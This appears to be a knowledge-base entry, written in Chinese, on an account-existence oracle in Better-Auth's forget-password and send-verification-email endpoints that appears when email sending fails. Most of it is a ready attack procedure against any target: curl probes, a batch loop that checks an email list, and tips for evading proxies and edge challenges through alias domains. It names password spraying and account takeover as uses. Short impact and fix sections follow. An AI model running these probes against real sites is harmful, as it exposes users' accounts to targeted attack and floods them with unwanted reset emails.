# Better-Auth /api/auth/forget-password 零凭据邮箱账号存在性枚举（两种发信异常形态）

## 结论

Better-Auth 的 `POST /api/auth/forget-password` 设计上对"邮箱不存在"静默返回
`200 {"status":true,"message":"If this email exists in our system, check your email for the reset link"}`（约 99B），
刻意不暴露账号是否存在。

但当**发信子系统（SMTP / 第三方 provider）出问题**时，"邮箱存在"这一支会在执行到发信步骤抛异常，
被框架兜成两种可观测形态之一，于是零凭据即可逐邮箱判定账号是否注册：

| 形态 | 已存在邮箱的响应 | 不存在邮箱的响应 |
|---|---|---|
| A（异常上抛） | `HTTP 500` + `content-length: 0`（空体） | `HTTP 200` + 99B 完整提示 |
| B（响应已被部分写出后截断） | `HTTP 200` + **15B** `{"status":true}` | `HTTP 200` + 99B 完整提示 |

**形态 B 最容易误判**：两端都是 200，只有 body 长度与体形态不同（15B vs 99B）。
只看状态码会直接得出"没有漏洞"的错误结论。

## 前置条件

- 后端为 Better-Auth（`/api/auth/*` 路由族：`sign-in/email`、`forget-password`、`send-verification-email` 可指纹）。
- 发信子系统处于异常/半异常状态。发信完全正常的站点两端都是 200 且体完全同形，不构成本条。
- 零账号、零 Cookie、零验证码（这两个端点不在 captcha 闸门内）。
- 必须直连：`curl --noproxy '*'`（走本机/平台代理会 TLS 握手失败或响应被改写）。
- 部分部署校验 `Origin`，带上 `Origin: https://<目标域>` 最稳。
- 主域被边缘质询（403 + HTML 挑战页）时，换同一 deployment 的别名域 `static.<主域>`。

## 复现步骤

```bash
T=https://<目标>; J='Content-Type: application/json'
```

### 0) 阴性基线（必做，决定本形态是否成立）

```bash
curl -sS -k --noproxy '*' -X POST "$T/api/auth/forget-password" \
  -H "$J" -H "Origin: $T" \
  --data "{\"email\":\"rnd$(date +%s)@example.org\",\"redirectTo\":\"/\"}" \
  -w '\n[%{http_code} len=%{size_download}]\n'
```

期望 `200` + 99B + `{"status":true,"message":"If this email exists in our system, check your email for the reset link"}`。
拿到别的形态（500 / 403 challenge / 404）说明当前样本不可用，先修通再判。

### 1) 阳性：已存在账号

```bash
curl -sS -k --noproxy '*' -X POST "$T/api/auth/forget-password" \
  -H "$J" -H "Origin: $T" \
  --data '{"email":"<已注册邮箱>","redirectTo":"/"}' \
  -w '\n[%{http_code} len=%{size_download}]\n'
# 形态 A：HTTP 500，len=0
# 形态 B：HTTP 200，len=15，body 恰为 {"status":true}
```

重复 2–3 次确认稳定（形态 B 实例 3/3 一致；形态 A 实例 5/5 一致）。

### 2) 用自建账号做阳性对照（不需要任何人的口令）

```bash
# 先走站点自有注册流程建一个账号，再拿它打同一个端点
curl -sS -k --noproxy '*' -X POST "$T/api/auth/forget-password" \
  -H "$J" -H "Origin: $T" \
  --data '{"email":"<刚注册的邮箱>","redirectTo":"/"}' \
  -w '\n[%{http_code} len=%{size_download}]\n'
# 同样落 15B（形态 B）或 500/0B（形态 A） ⇒ 判据方向坐实
```

### 3) 第二接口复核（排除单端点特例）

```bash
curl -sS -k --noproxy '*' -X POST "$T/api/auth/send-verification-email" \
  -H "$J" --data '{"email":"<已注册邮箱>","callbackURL":"/"}'
# 存在 → 500/0B 或 200/15B（与 forget-password 同形态）

curl -sS -k --noproxy '*' -X POST "$T/api/auth/send-verification-email" \
  -H "$J" --data "{\"email\":\"zz$RANDOM@example.org\",\"callbackURL\":\"/\"}"
# 不存在 → 200 {"status":true,...}
```

### 4) 批量判定（控制节奏，会真实触发发信）

```bash
while read -r EM; do
  curl -sS -k --noproxy '*' -o /dev/null -X POST "$T/api/auth/forget-password" \
    -H "$J" -H "Origin: $T" --data "{\"email\":\"$EM\",\"redirectTo\":\"/\"}" \
    -w "%{http_code} %{size_download} $EM\n"
  sleep 2
done < emails.txt
```

## 判据速查

| 观察 | 结论 |
|---|---|
| 已存在邮箱 → `500` + len 0，重复一致 | 形态 A 成立 |
| 已存在邮箱 → `200` + len 15（`{"status":true}`），不存在 → `200` + len 99 | 形态 B 成立 |
| 自建账号对照落在同一支 | 判据方向坐实 |
| 不存在邮箱 → `200` + len 99 | 阴性支成立 |
| 两端都 200 **且 body 完全同形同长** | 发信正常，非本形态 |
| 两端都 500 | 发信全挂，差分消失 |
| `404` / 路由不存在 | 目标不是 better-auth，先换指纹法 |
| `400 CAPTCHA verification failed` | 端点已被纳入 captcha 闸门 |
| `429` | better-auth rateLimiter，等窗口再验 |
| `403` + 边缘挑战 HTML | 主域被质询，换同 deployment 的 `static.<主域>` |

## 影响与定界

- 已证实：零凭据判定任意邮箱是否为平台账号，可用于把弱口令验证/密码喷洒精确瞄准真实账号，
  或验证 account-takeover 前的邮箱抢占。
- **未证实**：未取得会话、未读取邮件、未拿重置 token。它只是存在性 oracle。
- 枚举会真实触发发信（对已存在账号），批量跑会骚扰账号并消耗发信配额；本族实例单轮只打 6 个邮箱。
- 结论有时效：发信子系统修好后差分立即消失。

## 失败时的常见原因

1. **只比状态码**：形态 B 两端都是 200，必须比 `size_download` 与 body 全文（15 vs 99）。
2. **站点发信正常**：存在邮箱也回 99B —— 这是 better-auth 预期行为，本条不成立，别硬写。
3. **走代理**：TLS 失败或响应被改写 → `--noproxy '*'` / `trust_env=False`。
4. **缺 `Origin`**：部分部署回 403 INVALID_ORIGIN。
5. **主域被边缘质询**：403 + 挑战页 ≠ 路径不存在，换 `static.<主域>` 别名域。
6. **邮箱是未验证态**：对本条无影响（差分只看用户行是否存在），但会影响 sign-in 取证（回 `EMAIL_NOT_VERIFIED` 而非 401）。

## 修复口径

- 发信失败不要向上抛：统一 catch 后按"静默成功"返回，与防枚举语义对齐（同时消灭形态 A）。
- 进入发信分支前就把存在/不存在收敛到同一响应路径，先判邮箱再异步发信（消灭形态 B 的截断）。
- `forget-password` / `send-verification-email` 统一加 captcha + 按邮箱与 IP 双维度限流。

## 同族/关联条目

- `better-auth-send-verification-email-outside-captcha-gate-ano`（kb#863）：发信正常站点上两态同形，本条的反例基线。
- `better-auth-update-user-unauth-username-existence-enum-oracl`（kb#978）：用户名存在性枚举（is-username-available / update-user）。
- `gptvip-auth-captcha-svg-plaintext-replay`（kb#27242）：同族目标登录验证码明文可重放。
- `vercel-security-checkpoint-deployment-alias-domain-bypass`：别名域绕过边缘质询。